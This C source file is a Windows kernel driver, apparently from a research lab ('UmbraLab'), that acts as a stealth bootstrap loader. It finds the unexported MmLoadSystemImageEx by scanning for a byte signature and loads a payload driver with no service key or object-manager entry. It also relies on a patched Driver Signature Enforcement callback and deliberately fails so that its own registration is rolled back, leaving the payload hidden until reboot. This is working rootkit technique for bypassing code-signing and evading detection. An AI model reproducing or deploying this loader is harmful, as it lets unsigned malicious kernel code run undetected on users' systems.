/*
 * wcboot.sys - bootstrap loader
 *
 * Loads the payload driver (wincache_km.sys) with the internal
 * MmLoadSystemImageEx (not exported; located by a signature scan of nt), then
 * calls the payload's DriverEntry against a DRIVER_OBJECT built in pool that
 * is never inserted into the object manager: no service key, no
 * \Driver\<name> object.
 *
 * DseLoader has the DSE callback patched (SeCiCallbacks+0x20 ->
 * ZwFlushInstructionCache) while it starts this service, so the inner load's
 * signature validation passes.
 *
 * DriverEntry returns failure on purpose: IopLoadDriver then rolls back our
 * own service registration (DriverObject, module entry).
 *
 * The payload stays loaded until reboot: nothing is registered that could
 * unload it.
 */
#include <ntddk.h>
#include <ntimage.h>

extern PVOID PsLoadedModuleList;

typedef struct _WLDR {
    LIST_ENTRY InLoadOrderLinks;              /* 0x00 */
    LIST_ENTRY InMemoryOrderLinks;            /* 0x10 */
    LIST_ENTRY InInitializationOrderLinks;    /* 0x20 */
    PVOID DllBase;                            /* 0x30 */
    PVOID EntryPoint;                         /* 0x38 */
    ULONG SizeOfImage;                        /* 0x40 */
} WLDR, *PWLDR;

#define WCBOOT_PAYLOAD L"\\??\\C:\\UmbraLab\\km\\wincache_km.sys"

/* MmLoadSystemImageEx prologue, nt 26300 rva 0x9F40A0 (unique in the image) */
static const UCHAR g_sig[30] = {
    0x48,0x8b,0xc4,0x48,0x89,0x58,0x18,0x48,0x89,0x50,0x10,0x48,0x89,0x48,0x08,
    0x55,0x56,0x57,0x41,0x54,0x41,0x55,0x41,0x56,0x41,0x57,0x48,0x8d,0x68,0xb9
};

typedef NTSTATUS (*PFN_MMLOAD)(PUNICODE_STRING, PVOID, PVOID, ULONG, ULONG, PVOID*, PVOID*);
typedef struct _WCBOOT_DRV { DRIVER_OBJECT drv; DRIVER_EXTENSION ext; } WCBOOT_DRV;

static BOOLEAN Kptr(PVOID p) { return ((ULONG_PTR)p >> 47) == 0x1FFFF; }

static PLIST_ENTRY LdrHead(VOID)
{
    PLIST_ENTRY a = (PLIST_ENTRY)&PsLoadedModuleList;
    if (Kptr(a->Flink) && MmIsAddressValid(a->Flink) && a->Flink->Blink == a) return a;
    PLIST_ENTRY b = (PLIST_ENTRY)(*(PVOID*)&PsLoadedModuleList);
    if (Kptr(b) && MmIsAddressValid(b) && Kptr(b->Flink) &&
        MmIsAddressValid(b->Flink) && b->Flink->Blink == b) return b;
    return NULL;
}

static PVOID FindNtImage(ULONG* sizeOut)
{
    PLIST_ENTRY head = LdrHead();
    if (!head || head->Flink == head) return NULL;
    PWLDR e = (PWLDR)head->Flink;          /* ntoskrnl is the first entry */
    if (!Kptr(e->DllBase) || !e->SizeOfImage) return NULL;
    *sizeOut = e->SizeOfImage;
    return e->DllBase;
}

static PVOID ScanMmLoadSystemImageEx(PVOID base, ULONG size)
{
    PUCHAR p = (PUCHAR)base;
    for (ULONG i = 0; i + sizeof(g_sig) < size; i++) {
        if (p[i] != g_sig[0]) continue;
        if (RtlCompareMemory(p + i, g_sig, sizeof(g_sig)) == sizeof(g_sig)) return p + i;
    }
    return NULL;
}

/* RtlImageNtHeader is not declared by ntimage.h in this WDK; an implicit
   declaration made the caller truncate the pointer with movsxd, so parse the
   headers by hand. */
static IMAGE_NT_HEADERS64* Nth(VOID* base)
{
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)base;
    if (!base || dos->e_magic != IMAGE_DOS_SIGNATURE) return NULL;
    IMAGE_NT_HEADERS64* nt = (IMAGE_NT_HEADERS64*)((PUCHAR)base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return NULL;
    return nt;
}

static DRIVER_OBJECT* MakeDriverObject(PVOID base, PVOID sec, IMAGE_NT_HEADERS64* nt)
{
    WCBOOT_DRV* f = ExAllocatePool2(POOL_FLAG_NON_PAGED, sizeof(WCBOOT_DRV), 'bcdv');
    if (!f) return NULL;
    RtlZeroMemory(f, sizeof(*f));
    DRIVER_OBJECT* d = &f->drv;
    d->Type = 4;                            /* IO_TYPE_DRIVER */
    d->Size = sizeof(DRIVER_OBJECT);
    d->DriverExtension = &f->ext;
    f->ext.DriverObject = d;
    d->DriverStart = base;
    d->DriverSize = nt->OptionalHeader.SizeOfImage;
    d->DriverSection = sec;
    d->DriverInit = (PDRIVER_INITIALIZE)((PUCHAR)base + nt->OptionalHeader.AddressOfEntryPoint);
    return d;
}

NTSTATUS DriverEntry(PDRIVER_OBJECT drv, PUNICODE_STRING regPath)
{
    UNREFERENCED_PARAMETER(drv);
    UNREFERENCED_PARAMETER(regPath);

    ULONG ntSize = 0;
    PVOID ntBase = FindNtImage(&ntSize);
    if (!ntBase) { DbgPrint("[WCBOOT] nt base not found\n"); return STATUS_UNSUCCESSFUL; }
    PFN_MMLOAD pLoad = (PFN_MMLOAD)ScanMmLoadSystemImageEx(ntBase, ntSize);
    if (!pLoad) { DbgPrint("[WCBOOT] MmLoadSystemImageEx not found\n"); return STATUS_UNSUCCESSFUL; }
    DbgPrint("[WCBOOT] nt=%p MmLoadSystemImageEx=%p\n", ntBase, pLoad);

    UNICODE_STRING path;
    RtlInitUnicodeString(&path, WCBOOT_PAYLOAD);
    PVOID sec = NULL, base = NULL;
    NTSTATUS st = pLoad(&path, NULL, NULL, 0, 0, &sec, &base);
    DbgPrint("[WCBOOT] MmLoadSystemImageEx -> 0x%08X base=%p sec=%p\n", st, base, sec);
    if (!NT_SUCCESS(st) || !base) { return STATUS_UNSUCCESSFUL; }

    IMAGE_NT_HEADERS64* nt = Nth(base);
    if (!nt) { return STATUS_UNSUCCESSFUL; }

    DRIVER_OBJECT* d = MakeDriverObject(base, sec, nt);
    if (!d) { return STATUS_INSUFFICIENT_RESOURCES; }
    st = d->DriverInit(d, &path);
    DbgPrint("[WCBOOT] payload DriverEntry -> 0x%08X (drv=%p)\n", st, d);

    return STATUS_UNSUCCESSFUL;   /* roll our own service registration back */
}
